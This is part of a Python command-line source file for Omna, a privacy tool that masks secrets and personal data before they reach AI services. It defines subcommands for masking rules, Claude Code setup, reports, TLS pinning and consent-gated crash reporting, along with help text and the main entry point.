    s.add_argument("state", nargs="?", choices=["on", "off"]); add_port(s); s.set_defaults(fn=cmd_privacy_filter)
    s = sub.add_parser("tool-calls", help="what goes back into an agent's commands and files: secrets (off by default), personal data (on)")
    s.add_argument("kind", nargs="?", choices=["secrets", "personal"]); s.add_argument("state", nargs="?", choices=["on", "off"])
    s.set_defaults(fn=cmd_tool_calls)
    s = sub.add_parser("categories", help="what Omna masks; `categories off PHONE` lets a category through (never secrets)")
    s.add_argument("action", nargs="?", choices=["on", "off"]); s.add_argument("names", nargs="*"); add_port(s)
    s.set_defaults(fn=cmd_categories)
    s = sub.add_parser("allow", help="Never hide: leave this word or value visible from now on"); s.add_argument("value"); s.set_defaults(fn=cmd_allow)
    s = sub.add_parser("mask-always", help="Always mask: hide this word or value every time (a client, a project name)")
    s.add_argument("value"); s.add_argument("--label", default="CLIENT", help="the stand-in name, e.g. CLIENT -> [CLIENT_1]")
    s.set_defaults(fn=cmd_mask_always)
    s = sub.add_parser("forget", help="wipe the token registry"); s.set_defaults(fn=cmd_forget)
    s = sub.add_parser("init", help="wire Claude Code (and, on a Mac, the system proxy + certificate)"); add_port(s)
    s.add_argument("--project", action="store_true", help="write ./.claude/settings.json instead of ~/.claude/settings.json")
    s.add_argument("--no-system", dest="no_system", action="store_true", help="skip the Mac system-wide proxy + certificate; Claude Code only")
    s.add_argument("--details", action="store_true", help="print every step, including the administrator commands")
    s.set_defaults(fn=cmd_init)
    s = sub.add_parser("uninstall", help="remove Omna and delete its data on this Mac (keeps the Keychain proof key)",
                       description="Remove Omna from this Mac. Undoes its settings (Claude Code, the Mac's proxy and "
                       "certificate) and deletes Omna's data on this Mac: ~/.omna, the smart masking models and "
                       "old leftovers. Keeps the Keychain proof key, so a reinstall continues the same record chain. "
                       "Reports you saved elsewhere are not touched.")
    s.add_argument("--project", action="store_true"); s.set_defaults(fn=cmd_uninstall)
    s = sub.add_parser("menubar", help="the menu bar icon: on/off, today's counts, pause, settings, Export Proof Report"); add_port(s); s.set_defaults(fn=cmd_menubar)
    s = sub.add_parser("report", help="weekly summary from the receipts (text, --json, --html FILE, --export FILE, --merge FILES)")
    s.add_argument("--days", type=int, default=7); s.add_argument("--json", action="store_true"); s.add_argument("--html", metavar="FILE")
    s.add_argument("--export", metavar="FILE", help="write a counts-only file safe to hand to a company admin")
    s.add_argument("--merge", nargs="+", metavar="FILE", help="add up exported files into a company + per-department view")
    s.set_defaults(fn=cmd_report)
    s = sub.add_parser("dashboard", help="open the live dashboard in your browser")
    add_port(s); s.set_defaults(fn=cmd_dashboard)
    s = sub.add_parser("mappings", help="open the mappings review screen in your browser")
    add_port(s); s.set_defaults(fn=cmd_mappings)
    s = sub.add_parser("receipts", help="open the Receipts page in your browser: one line per message you sent")
    add_port(s); s.set_defaults(fn=cmd_receipts)
    s = sub.add_parser("enroll", help="tag this machine with an organisation/department for company reports")
    s.add_argument("--org", default="", help="organisation name")
    s.add_argument("--dept", default="", help="department name")
    s.add_argument("--forget", action="store_true", help="remove the tags and the device id")
    s.set_defaults(fn=cmd_enroll)
    s = sub.add_parser("tools", help="show tool policy (on/off)"); s.set_defaults(fn=cmd_tools)
    s = sub.add_parser("enable", help="turn a tool on (claude-code, aider, codex also wire it)"); s.add_argument("tool"); add_port(s); s.set_defaults(fn=cmd_enable)
    s = sub.add_parser("disable", help="turn a tool off (claude-code, aider, codex also unwire it)"); s.add_argument("tool"); add_port(s); s.set_defaults(fn=cmd_disable)
    s = sub.add_parser("apps", help="show app policy (mask/bypass)"); s.set_defaults(fn=cmd_apps)
    s = sub.add_parser("bypass", help="`bypass app NAME` — never mask this app's traffic"); add_port(s)
    s.add_argument("kind", choices=["app"]); s.add_argument("name"); s.set_defaults(fn=cmd_bypass)
    s = sub.add_parser("capture", help="`capture app NAME` — also check an app that ignores the system proxy"); add_port(s)
    s.add_argument("kind", choices=["app"]); s.add_argument("name"); s.set_defaults(fn=cmd_capture)
    s = sub.add_parser("hosts", help="show, or add/remove, the hostnames counted as AI"); add_port(s)
    s.add_argument("action", nargs="?", choices=["add", "remove"]); s.add_argument("host", nargs="?")
    s.set_defaults(fn=cmd_hosts)
    s = sub.add_parser("crash", help="what broke on this machine (kept locally; sent only if you said yes)")
    s.add_argument("--show", type=int, metavar="N", help="print crash N in full")
    s.add_argument("--send", action="store_true", help="send the pending reports now")
    s.add_argument("--issue", action="store_true", help="open a GitHub issue pre-filled with the report instead")
    s.add_argument("--always", action="store_true", help="send crash reports automatically from now on")
    s.add_argument("--never", action="store_true", help="never send crash reports (they stay on this machine)")
    s.add_argument("--clear", action="store_true", help="delete the local crash log")
    s.set_defaults(fn=cmd_crash)
    s = sub.add_parser("verify-model", help="re-hash the on-device model and check it against its pinned hash")
    s.set_defaults(fn=cmd_verify_model)
    s = sub.add_parser("tls", help="how Omna verifies the AI provider on the way out")
    s.add_argument("action", nargs="?", choices=["strict", "default", "pin", "unpin"])
    s.add_argument("host", nargs="?")
    s.add_argument("--save", action="store_true", help="actually store the pins that `pin` shows")
    add_port(s); s.set_defaults(fn=cmd_tls)
    s = sub.add_parser("version", help="the installed version"); s.set_defaults(fn=cmd_version)
    s = sub.add_parser("welcome", help="the welcome screen you saw after installing")
    s.add_argument("--chrome", action="store_true", help="also say: quit Chrome and open it again")
    s.add_argument("--claude-code", action="store_true", help="also say: restart your open Claude Code windows")
    s.add_argument("--new-window", action="store_true", help="also say: open a new Terminal window first")
    s.set_defaults(fn=cmd_welcome)
    return p


def _command_helps() -> list[tuple[str, str]]:
    sub = next(a for a in build_parser()._actions if isinstance(a, argparse._SubParsersAction))
    return [(a.dest, a.help or "") for a in sub._choices_actions]


def all_commands() -> list[str]:
    return [name for name, _ in _command_helps()]


def help_text() -> str:
    """`omna help`: the 9 main commands."""
    rows = "\n".join(f"  {c:<25}{what}" for c, what in MAIN_COMMANDS)
    return f"Omna hides secrets and personal data before any AI sees them.\n\n{rows}\n\nEvery command: omna help all"


def help_all_text() -> str:
    """`omna help all`: every command, one line each (wrapped at 80)."""
    import textwrap

    rows = [textwrap.fill(what, width=80, initial_indent=f"  omna {name:<16}", subsequent_indent=" " * 23)
            for name, what in _command_helps()]
    return "\n".join(["Every Omna command.", "", *rows, "", "The options of one command: omna help COMMAND"])


def maybe_ask_about_crashes(cmd: str) -> None:
    """Ask the one crash-reporting question, at the right moment or not at all.

    Four gates, all of which must pass (#132):
      - something actually broke and has not been sent;
      - we have never asked (a "no" is final);
      - there is a real terminal — never prompt a script, a hook, or a daemon;
      - this is not `ensure`, which the Claude Code SessionStart hook runs, and
        which must stay silent because anything it prints becomes model context.
    After a yes, anything still pending is sent immediately.
    """
    if cmd in ("ensure", "menubar", "start", "uninstall"):   # uninstall: the program is gone by now
        return
    try:
        if not (sys.stdin.isatty() and sys.stderr.isatty()):
            return
        if not crashlog.should_ask():
            if crashlog.may_send():
                from . import crashsend

                crashsend.send_pending()
            return
        from . import crashsend

        if crashsend.ask_and_remember(crashlog.unsent()):
            crashsend.send_pending()
    except Exception:
        return  # consent plumbing must never break a command


def main(argv: list[str] | None = None) -> int:
    args = sys.argv[1:] if argv is None else argv
    config.tidy_no_proxy()  # a "[::1]" in NO_PROXY used to crash every httpx call (Muse B1)
    if args[:1] == ["native-host"]:
        # Chrome runs this for Omna for Chrome (finding 6) with arguments of
        # its own (the caller's origin; a window handle on Windows), so it is
        # handled before argparse, which would refuse them.
        return extension_auth.native_host_main(args[1:])
    if args in (["--version"], ["-V"]):
        return cmd_version(None)           # B28
    # One help command (owner 2026-12-25): `omna help` and `omna help all`.
    # `--help` / `-h` print the same two screens; no screen names them.
    helps, alls = {"help", "--help", "-h"}, {"all", "--all"}
    if not args or (len(args) == 1 and args[0] in helps):
        print(help_text())
        return 0
    if len(args) == 2 and set(args) & helps and set(args) & alls:
        print(help_all_text())
        return 0
    if len(args) == 2 and args[0] == "help":
        args = argv = [args[1], "--help"]      # `omna help status`
    parser = build_parser()
    if args and not args[0].startswith("-"):
        # A typo gets one helpful line, not the whole usage wall (client test 2026-11-21, #21).
        cmds = next((list(x.choices) for x in getattr(parser, "_actions", [])
                     if isinstance(x, argparse._SubParsersAction)), None)
        if cmds and args[0] not in cmds:
            import difflib
            near = difflib.get_close_matches(args[0], cmds, n=1)
            hint = f" — did you mean `omna {near[0]}`?" if near else ""
            print(f"omna: unknown command '{args[0]}'{hint}  (all commands: `omna help all`)", file=sys.stderr)
            return 2
    a = parser.parse_args(argv)
    try:
        rc = a.fn(a)
        maybe_ask_about_crashes(a.cmd)
        return rc
    except (KeyboardInterrupt, SystemExit):
        raise
    except BrokenPipeError:
        # The output was cut short (`omna log | head`): not a crash (client
        # test 2026-11-21, #20). Point stdout at nowhere so Python's own flush
        # at exit does not raise again.
        try:
            sys.stdout = open(os.devnull, "w")
        except OSError:
            pass
        return 0
    except BaseException as e:
        # Record it locally (masked, never sent — see crashlog.py) and then let
        # it surface exactly as it would have, so nothing is swallowed.
        crashlog.record(e, where=f"cli:{a.cmd}")
        print(f"omna: this crashed. It was recorded locally — run `omna crash` to see it "
              f"(nothing was sent anywhere).", file=sys.stderr)
        raise


if __name__ == "__main__":
    sys.exit(main())
